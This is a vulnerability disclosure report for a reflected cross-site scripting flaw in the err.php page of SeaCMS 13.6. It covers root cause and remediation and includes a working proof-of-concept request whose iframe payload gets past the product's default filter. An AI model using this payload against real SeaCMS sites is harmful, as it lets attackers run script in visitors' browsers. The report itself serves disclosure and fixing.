# SeaCMS 13.6 `err.php` `errtxt` Reflected Cross-Site Scripting

## Submission Fields

- Vendor: SeaCMS
- Product: SeaCMS
- Affected version: 13.6, verified
- Component: `err.php`
- Vulnerability class: Reflected Cross-Site Scripting
- CWE: CWE-79
- Suggested CVSS v3.1: 6.1, `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`
- Authentication required: No
- User interaction: Required
- Remote attack vector: Yes

## Description

SeaCMS 13.6 reflects the `errtxt` query parameter inside a `<textarea>` on the video error-reporting page without context-appropriate HTML escaping. An attacker can close the textarea and inject active HTML/JavaScript. The default webscan blocks simple `<script>` payloads, but it does not block all executable HTML contexts.

## Root Cause

`seacms/err.php:19`:

```php
$errtxt2=$_GET['errtxt'];
```

`seacms/err.php:122`:

```php
<textarea ...><?php  echo $errtxt2 ?></textarea>
```

The value is not encoded with `htmlspecialchars()`.

## Proof of Concept

```http
GET /err.php?id=2&errtxt=%3C%2Ftextarea%3E%3Ciframe%20src%3Djavascript%3Aparent.document.documentElement.setAttribute('data-c007'%2C'ok')%3E%3C%2Fiframe%3E%3Ctextarea%3E HTTP/1.1
Host: <target>
```

## Observed Result

The payload bypassed the default filter and rendered:

```html
<iframe src="javascript:parent.document.documentElement.setAttribute('data-c007','ok')"></iframe>
```

Browser validation confirmed `document.documentElement.getAttribute("data-c007")` returned `ok`.

## Expected Result

The parameter should be displayed only as textarea text, not interpreted as markup.

## Remediation

- Encode `errtxt` with `htmlspecialchars($errtxt2, ENT_QUOTES, 'UTF-8')` before output.
- Prefer server-side validation and HTML escaping at each output sink.
- Harden CSP to disallow `javascript:` frame sources.